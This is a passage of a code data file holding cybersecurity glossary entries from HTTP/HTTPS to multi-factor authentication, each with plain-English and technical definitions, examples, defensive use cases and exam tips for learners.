      "Real users have zero reason to touch a honeypot—so any connection to it is an immediate high-confidence alert.",
    relatedSlugs: ["ids-vs-ips", "threat-intelligence", "sandbox"],
  },
  {
    slug: "http-https",
    term: "HTTP / HTTPS",
    acronym: "HTTP/S",
    fullForm: "Hypertext Transfer Protocol & Hypertext Transfer Protocol Secure",
    letter: "H",
    category: "Networking",
    level: "Beginner",
    plainEnglish:
      "HTTP (Hypertext Transfer Protocol) and HTTPS (Hypertext Transfer Protocol Secure) are the rules web browsers and servers use to communicate. HTTP sends data like an open postcard anyone on public Wi-Fi can read, whereas HTTPS seals it inside an encrypted TLS envelope so passwords stay private.",
    technicalDefinition:
      "Hypertext Transfer Protocol (port 80) is an application-layer protocol for web communication; HTTPS (port 443) wraps HTTP inside TLS encryption for confidentiality, integrity, and server authentication.",
    realWorldExample:
      "When you type your password on an `https://` site, café Wi-Fi eavesdroppers only see scrambled bytes; on `http://`, your password flies in plain text.",
    realWorldUseCase:
      "HTTPS is mandatory across modern websites, APIs, and payment gateways; browsers mark plain HTTP sites as 'Not Secure'.",
    diagramId: "tls-handshake",
    examTip:
      "HTTP = Port 80 (plaintext). HTTPS = Port 443 (HTTP + TLS). Status codes: 2xx OK, 3xx Redirect, 4xx Client Error, 5xx Server Error.",
    relatedSlugs: ["ssl-tls", "certificate-authority", "mitm"],
  },

  // I
  {
    slug: "iam",
    term: "Identity and Access Management",
    acronym: "IAM",
    letter: "I",
    category: "Access & Cloud",
    level: "Beginner",
    plainEnglish:
      "The central system that manages user accounts, logins, MFA, and permissions across all apps and cloud servers in an organization.",
    technicalDefinition:
      "A framework of policies and technologies ensuring the right individuals and machine identities have appropriate access to technology resources.",
    realWorldExample:
      "When a new intern joins, IAM creates one SSO login granting them access to Slack and GitHub—and when they leave, disabling that single IAM profile revokes everything instantly.",
    realWorldUseCase:
      "Core pillar of AWS IAM, Google Cloud IAM, Okta, and Microsoft Entra ID for managing users, service accounts, and least-privilege roles.",
    examTip:
      "IAM answers four things: Identification, Authentication, Authorization, and Auditing (logging who did what).",
    relatedSlugs: ["rbac", "least-privilege", "mfa"],
  },
  {
    slug: "icmp",
    term: "Internet Control Message Protocol",
    acronym: "ICMP",
    letter: "I",
    category: "Networking",
    level: "Core Exam",
    plainEnglish:
      "The network's diagnostic messenger used by `ping` and `traceroute` to check if another computer is reachable or why a packet couldn't arrive.",
    technicalDefinition:
      "A Layer 3 network diagnostic and error-reporting protocol used by network devices to send operational status messages such as Echo Request/Reply and Destination Unreachable.",
    realWorldExample:
      "When your Wi-Fi feels dead and you run `ping 8.8.8.8` in a terminal, your computer sends ICMP Echo Requests to test connectivity and latency.",
    realWorldUseCase:
      "Used daily by network admins for troubleshooting (`ping`, `traceroute`), though firewalls sometimes limit ICMP to prevent reconnaissance or ICMP floods.",
    examTip:
      "ICMP operates at Network Layer (Layer 3) and does NOT use TCP or UDP port numbers.",
    relatedSlugs: ["osi-model", "ip-address", "ddos"],
  },
  {
    slug: "ids-vs-ips",
    term: "IDS vs IPS",
    acronym: "IDS / IPS",
    letter: "I",
    category: "Defense & Operations",
    level: "Core Exam",
    plainEnglish:
      "An IDS is a security camera that alerts you when a burglar enters; an IPS is an automated security door that blocks the burglar in real time.",
    technicalDefinition:
      "An Intrusion Detection System (IDS) passively monitors traffic/logs and raises alerts on malicious patterns, while an Intrusion Prevention System (IPS) sits inline to actively drop or block malicious packets.",
    realWorldExample:
      "Snort or Suricata running in IDS mode logs a port scan alert to the SOC dashboard; in IPS mode, it immediately drops packets from the scanning IP.",
    realWorldUseCase:
      "Deployed at enterprise network perimeters and cloud VPCs using signature-based and anomaly-based detection rules.",
    examTip:
      "IDS = Passive (Detect & Alert, out-of-band). IPS = Active (Detect & Block, inline).",
    relatedSlugs: ["firewall", "siem", "soc"],
  },
  {
    slug: "incident-response",
    term: "Incident Response",
    acronym: "IR",
    letter: "I",
    category: "Defense & Operations",
    level: "Core Exam",
    plainEnglish:
      "The organized step-by-step emergency plan a team follows when a cyberattack or data breach actually happens.",
    technicalDefinition:
      "A structured methodology for handling security breaches or cyberattacks—minimizing damage, containing threats, recovering systems, and learning from root causes.",
    realWorldExample:
      "When a laptop gets hit by ransomware, the IR team doesn't panic or wipe it blindly—they isolate it from Wi-Fi, preserve logs, reset leaked tokens, restore clean backups, and patch the entry bug.",
    realWorldUseCase:
      "Followed by CSIRT and SOC teams using the NIST SP 800-61 lifecycle during breaches, phishing outbreaks, and cloud compromises.",
    examTip:
      "Memorize the NIST IR lifecycle: 1. Preparation, 2. Detection & Analysis, 3. Containment, Eradication & Recovery, 4. Post-Incident Activity.",
    relatedSlugs: ["soc", "edr", "ransomware"],
  },
  {
    slug: "ip-address",
    term: "IP Address & Subnetting",
    acronym: "IPv4 / IPv6",
    letter: "I",
    category: "Networking",
    level: "Beginner",
    plainEnglish:
      "The unique digital mailing address assigned to every device on a network so packets know where to go and where to reply.",
    technicalDefinition:
      "A numerical logical identifier at Layer 3 (32-bit IPv4 like `192.168.1.10` or 128-bit IPv6) divided by a subnet mask/CIDR prefix into a Network ID and Host ID.",
    realWorldExample:
      "Just like a street address needs a city + house number, `192.168.1.10/24` says `192.168.1` is the neighborhood (network) and `.10` is your specific device (host).",
    realWorldUseCase:
      "Used in routing tables, firewall allow/block rules, server logs, and segmenting corporate networks (e.g., separating Guest Wi-Fi from Finance servers).",
    examTip:
      "Know private IPv4 ranges for exams: `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16` (RFC 1918), and loopback `127.0.0.1`.",
    relatedSlugs: ["mac-address", "nat", "vlan"],
  },

  // J
  {
    slug: "jailbreaking-and-rooting",
    term: "Jailbreaking & Rooting",
    letter: "J",
    category: "Access & Cloud",
    level: "Beginner",
    plainEnglish:
      "Removing the built-in OS safety locks on an iPhone (jailbreaking) or Android phone (rooting) to gain full administrator control.",
    technicalDefinition:
      "Escalating privileges on mobile operating systems to bypass vendor sandboxing, signature verification, and OS-level security restrictions.",
    realWorldExample:
      "Mobile penetration testers root a test Android phone so they can inspect app traffic, hook functions with Frida, and check if banking apps store secrets unsafely.",
    realWorldUseCase:
      "Banking and UPI apps actively detect rooted/jailbroken devices on startup and block access because malware on a rooted phone can bypass app isolation.",
    examTip:
      "Rooting weakens OS sandboxing—which is why enterprise MDM (Mobile Device Management) blocks rooted devices from corporate email.",
    relatedSlugs: ["privilege-escalation", "sandbox", "api-security"],
  },
  {
    slug: "jwt",
    term: "JSON Web Token",
    acronym: "JWT",
    letter: "J",
    category: "Web Security",
    level: "Intermediate",
    plainEnglish:
      "A compact, digitally signed 'VIP wristband' sent to your browser after login that proves who you are on every API request.",
    technicalDefinition:
      "An open standard (RFC 7519) defining a URL-safe, three-part token (`Header.Payload.Signature`) used for stateless authentication and claims exchange.",
    realWorldExample:
      "After logging into a web app, the backend signs a JWT saying `{ userId: 42, role: 'student' }`. Even though anyone can Base64-decode the payload, only the server can create a valid signature.",
    realWorldUseCase:
      "Widely used in single-page apps (React/Next.js), mobile backends, and OAuth 2.0 / OpenID Connect identity flows.",
    examTip:
      "JWT payloads are Base64URL-encoded, NOT encrypted! Never put passwords inside a JWT, and never allow the insecure `'alg': 'none'` header.",
    relatedSlugs: ["oauth-2", "digital-signature", "api-security"],
  },

  // K
  {
    slug: "kerberos",
    term: "Kerberos",
    letter: "K",
    category: "Access & Cloud",
    level: "Intermediate",
    plainEnglish:
      "A ticket-based login system used inside corporate networks so you sign in once in the morning and automatically access printers, file shares, and apps all day.",
    technicalDefinition:
      "A symmetric-key network authentication protocol (TCP/UDP port 88) using a Key Distribution Center (KDC) and time-stamped cryptographic tickets instead of sending passwords repeatedly.",
    realWorldExample:
      "In Windows Active Directory offices, you unlock your PC once and Kerberos hands your computer encrypted tickets to open shared company folders without retyping passwords.",
    realWorldUseCase:
      "Core authentication backbone of Windows Active Directory; red teams and defenders closely monitor Kerberoasting and Golden Ticket attacks.",
    examTip:
      "Kerberos uses Port 88, relies on synchronized clocks (within ~5 minutes), and issues TGTs (Ticket Granting Tickets).",
    relatedSlugs: ["iam", "authentication-vs-authorization", "symmetric-encryption"],
  },
  {
    slug: "keylogger",
    term: "Keylogger",
    letter: "K",
    category: "Threats & Attacks",
    level: "Beginner",
    plainEnglish:
      "Spyware or a tiny hardware plug that secretly records every key you type—including passwords, bank PINs, and private chats.",
    technicalDefinition:
      "A surveillance tool (software hook or physical hardware inline tap) that captures keystrokes and sends them to an unauthorized party.",
    realWorldExample:
      "A malicious cracked software installer silently adds a background keylogger that steals saved Gmail and crypto login credentials.",
    realWorldUseCase:
      "Detected by EDR behavioral alerts (hooking OS keyboard APIs); neutralized by MFA/passkeys since stolen passwords alone are useless without the second factor.",
    examTip:
      "Passkeys / hardware FIDO2 keys and MFA protect accounts even if a keylogger steals your password.",
    relatedSlugs: ["malware", "trojan-horse", "mfa"],
  },
  {
    slug: "key-exchange",
    term: "Key Exchange (Diffie-Hellman)",
    acronym: "DH / ECDHE",
    letter: "K",
    category: "Cryptography",
    level: "Intermediate",
    plainEnglish:
      "A clever math trick that lets two strangers agree on the exact same secret key over a public wire—even if an eavesdropper hears every message.",
    technicalDefinition:
      "A cryptographic protocol enabling two parties to establish a shared symmetric secret over an insecure channel using modular arithmetic or elliptic curves.",
    realWorldExample:
      "Think of mixing paint: both sides start with public yellow paint, mix in their own secret color, swap the mixtures publicly, and add their secret color again—ending up with the exact same final shade no watcher can reverse.",
    realWorldUseCase:
      "Used in every modern HTTPS TLS 1.3 connection (`ECDHE`), SSH session, and Signal/WhatsApp end-to-end encryption for Forward Secrecy.",
    examTip:
      "Diffie-Hellman by itself lacks authentication (vulnerable to MITM), so TLS pairs it with digital certificates.",
    relatedSlugs: ["ssl-tls", "asymmetric-encryption", "mitm"],
  },

  // L
  {
    slug: "lateral-movement",
    term: "Lateral Movement",
    letter: "L",
    category: "Threats & Attacks",
    level: "Intermediate",
    plainEnglish:
      "Once a hacker breaks into one low-level employee laptop, they quietly hop sideways from computer to computer hunting for the main admin server.",
    technicalDefinition:
      "Post-exploitation techniques used by attackers to pivot through an internal network, harvesting credentials and abusing remote tools (RDP, SMB, SSH) to reach high-value targets.",
    realWorldExample:
      "An attacker phishes an HR intern's laptop, steals cached network credentials, and uses RDP/PsExec to jump to the company's backup server.",
    realWorldUseCase:
      "Blocked using network micro-segmentation (VLANs), Zero Trust, disabling local admin reuse, and monitoring internal East-West traffic in a SIEM.",
    examTip:
      "North-South traffic = Internet <-> Internal. East-West traffic = Server <-> Server (where lateral movement happens).",
    relatedSlugs: ["zero-trust", "privilege-escalation", "vlan"],
  },
  {
    slug: "least-privilege",
    term: "Least Privilege (Principle of)",
    acronym: "PoLP",
    letter: "L",
    category: "Access & Cloud",
    level: "Beginner",
    plainEnglish:
      "Give every user, app, and server only the minimum permissions needed to do its job—and nothing extra.",
    technicalDefinition:
      "A foundational security principle requiring that every subject (user, process, or service) be granted only the bare minimum privileges and duration necessary to perform authorized tasks.",
    realWorldExample:
      "A reporting script that only needs to read sales numbers should get `READ` permission on one table—not full `ADMIN` rights to delete the entire database.",
    realWorldUseCase:
      "Applied across Linux (`sudo` rules), AWS IAM policies, Kubernetes RBAC, and daily engineering practice (don't browse the web as Administrator/root).",
    examTip:
      "Least Privilege limits the 'blast radius': if an account gets hacked, the damage stays small.",
    relatedSlugs: ["rbac", "access-control", "zero-trust"],
  },
  {
    slug: "load-balancer",
    term: "Load Balancer",
    letter: "L",
    category: "Networking",
    level: "Beginner",
    plainEnglish:
      "A traffic cop sitting in front of multiple web servers that spreads incoming visitors evenly so no single server crashes.",
    technicalDefinition:
      "A reverse proxy or network device (Layer 4 or Layer 7) that distributes incoming client requests across a pool of backend servers while performing health checks and TLS termination.",
    realWorldExample:
      "During a college exam results rush, a load balancer splits 50,000 students across 10 identical backend servers and skips any server that stops responding.",
    realWorldUseCase:
      "Core building block of high-availability websites (NGINX, AWS ALB, Cloudflare) protecting the 'Availability' pillar of the CIA Triad.",
    examTip:
      "Load balancers boost Availability (fault tolerance) and can also offload SSL/TLS decryption and enforce WAF rules.",
    relatedSlugs: ["proxy-server", "cia-triad", "ddos"],
  },

  // M
  {
    slug: "mac-address",
    term: "MAC Address",
    acronym: "MAC",
    letter: "M",
    category: "Networking",
    level: "Beginner",
    plainEnglish:
      "The permanent hardware serial number burned onto your laptop or phone's Wi-Fi/Ethernet chip for talking on a local network.",
    technicalDefinition:
      "A 48-bit (6-byte) Media Access Control address formatted in hexadecimal (e.g., `00:1A:2B:3C:4D:5E`) used at OSI Layer 2 (Data Link) to identify network interfaces on a LAN.",
    realWorldExample:
      "The first 3 bytes (`00:1A:2B`) identify the chip maker (like Intel or Apple), while the last 3 bytes identify your specific network card.",
    realWorldUseCase:
      "Used by Ethernet switches to forward local frames, and by Wi-Fi routers for MAC filtering—though MACs can be spoofed in software, so modern phones randomize them on public Wi-Fi for privacy.",
    examTip:
      "MAC = Layer 2 physical/hardware address (local LAN only). IP = Layer 3 logical address (routed across the internet).",
    relatedSlugs: ["arp", "router-vs-switch", "osi-model"],
  },
  {
    slug: "malware",
    term: "Malware",
    letter: "M",
    category: "Threats & Attacks",
    level: "Beginner",
    plainEnglish:
      "Any software written with harmful intent—an umbrella term covering viruses, worms, trojans, ransomware, spyware, and rootkits.",
    technicalDefinition:
      "Malicious software designed to infiltrate, damage, disrupt, spy on, or gain unauthorized control over computer systems without informed user consent.",
    realWorldExample:
      "Downloading a 'free cracked PDF editor' that secretly installs ransomware and steals saved browser passwords.",
    realWorldUseCase:
      "Analyzed by malware analysts inside isolated sandboxes using static analysis (strings, hashes, YARA) and dynamic behavioral analysis.",
    examTip:
      "Know the family differences: Virus needs a host file; Worm self-spreads over networks; Trojan pretends to be helpful; Ransomware encrypts for money.",
    relatedSlugs: ["ransomware", "trojan-horse", "worm"],
  },
  {
    slug: "mitm",
    term: "Man-in-the-Middle Attack",
    acronym: "MITM",
    letter: "M",
    category: "Threats & Attacks",
    level: "Core Exam",
    plainEnglish:
      "An attacker secretly sitting between you and the server you're talking to, reading or changing messages before forwarding them along.",
    technicalDefinition:
      "An active eavesdropping and interception attack in which an adversary relays and potentially alters communications between two parties who believe they are communicating directly.",
    realWorldExample:
      "A hacker sets up a fake free Wi-Fi hotspot called `'Airport_Free_WiFi'` and intercepts unencrypted logins or downgrades weak connections.",
    realWorldUseCase:
      "Stopped by end-to-end HTTPS/TLS (with HSTS), SSH host key verification, and encrypted VPN tunnels on untrusted networks.",
    diagramId: "mitm-vs-vpn",
    examTip:
      "MITM attacks break both Confidentiality (reading) and Integrity (modifying) in the CIA Triad.",
    relatedSlugs: ["vpn", "arp", "ssl-tls"],
  },
  {
    slug: "mfa",
    term: "Multi-Factor Authentication",
    acronym: "MFA",
    letter: "M",
    category: "Access & Cloud",
    level: "Beginner",
    plainEnglish:
      "Proving your identity with at least two different types of evidence—like your password PLUS a code on your phone or your fingerprint.",
    technicalDefinition:
      "An authentication control requiring two or more independent verification factors from distinct categories: Knowledge (password/PIN), Possession (phone/hardware key), and Inherence (biometrics).",
    realWorldExample:
      "Even if a hacker guesses your Gmail password, they still get stopped because Google asks for the 6-digit authenticator prompt on your phone.",
    realWorldUseCase:
      "Mandatory across banking, cloud consoles (AWS/Azure), corporate VPNs, and GitHub; hardware FIDO2/Passkeys are phishing-resistant MFA.",
    examTip:
      "Entering a password + secret question is NOT true MFA (both are 'Something you know'). You must mix different factor categories!",
    relatedSlugs: ["authentication-vs-authorization", "phishing", "iam"],
  },
];
